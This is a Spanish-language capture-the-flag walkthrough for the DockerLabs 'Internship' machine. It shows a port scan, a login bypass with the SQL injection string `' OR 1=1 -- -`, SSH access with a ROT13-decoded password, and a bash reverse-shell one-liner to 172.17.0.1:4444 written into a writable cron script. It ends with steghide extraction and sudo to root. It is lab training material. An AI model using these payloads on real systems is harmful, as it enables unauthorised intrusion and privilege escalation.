# Internship (DockerLabs) — Writeup

Dificultad: fácil

Esta máquina es el típico ejercicio de laboratorio que te recuerda que, aunque estemos en 2024, hay gente que sigue dejando la puerta de casa abierta de par en par. La estructura es clásica: un login con SQLi, un poco de ofuscación básica y una escalada de privilegios que requiere estar atento a lo que se mueve en el sistema. Nada que un par de cafés no pueda resolver en una tarde tonta.

IP de laboratorio: `172.17.0.2`

---

## Planteamiento

El acceso inicial pasa por saltarse un formulario de login mediante inyección SQL y buscar credenciales expuestas en el servidor web. Una vez dentro por SSH, la partida se gana controlando procesos automáticos del sistema y usando esteganografía para extraer la última clave necesaria para ser root.

---

## Paso 0: desplegar el laboratorio

```bash
unzip internship.zip
sudo bash auto_deploy.sh internship.tar
```

---

## Paso 1: escaneo de puertos

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 172.17.0.2
```

El escaneo es rápido. Tenemos el puerto 22 para SSH y el 80 para el servidor web. Lo de siempre. Lo interesante aquí es que el servidor web necesita que añadamos el dominio gatekeeperhr.com a nuestro /etc/hosts para resolverlo correctamente. Sin eso, el servidor ni te mira.

---

## Paso 2: acceso inicial

Al entrar en la web, el formulario de inicio de sesión huele a problemas desde lejos. Probamos la vieja confiable: `' OR 1=1 -- -`. Como sospechaba, entramos directos al panel de control. A veces la sencillez es desesperante.

Explorando un poco el sitio, encuentro un directorio llamado /spam. Ahí dentro hay un texto que parece estar en ROT13. Lo paso por un conversor y obtengo una contraseña. Con esa clave y el usuario pedro, entro por SSH.

```bash
ssh pedro@172.17.0.2
```

---

## Paso 3: escalada a valentina

Ya dentro, toca mirar qué hace el sistema por su cuenta. En /opt hay un script que se ejecuta cada poco tiempo. Lo mejor es que tengo permisos de escritura. Modifico el script para que me devuelva una reverse shell y, efectivamente, a los pocos minutos recibo conexión como valentina.

```bash
echo "bash -c 'bash -i >& /dev/tcp/172.17.0.1/4444 0>&1'" > /opt/script.sh
```

---

## Paso 4: de valentina a root

Ahora viene la parte curiosa. Entre los archivos de valentina hay una imagen. Me la descargo a mi máquina local para ver qué esconde. Uso steghide para sacar el contenido, ya que tiene toda la pinta de ocultar algo.

```bash
steghide extract -sf imagen.jpg
```

Efectivamente, dentro sale un archivo secret.txt con una contraseña. Resulta que esta clave es la que valentina necesita para ejecutar comandos como sudo. Hago un sudo -l, veo que puedo ejecutar cualquier cosa con sudo y simplemente lanzo un bash para convertirme en root.

```bash
sudo bash
```

---

## Conclusión

La lección aquí es que no importa lo avanzado que sea tu sistema si permites que cualquier usuario escriba en scripts que ejecuta el root o si guardas contraseñas en archivos ocultos dentro de imágenes. A mí lo que más me mosquea es seguir viendo inyecciones SQL tan básicas, pero bueno, mientras existan, los que nos dedicamos a esto tendremos trabajo. La seguridad está en los detalles, no en ponerle candados a la puerta de entrada si luego dejas la llave debajo del felpudo.

---

Basado en el writeup de IHATEFW: https://github.com/IHATEFW/Writeups/blob/main/DockerLabs-Facil/Internship.md
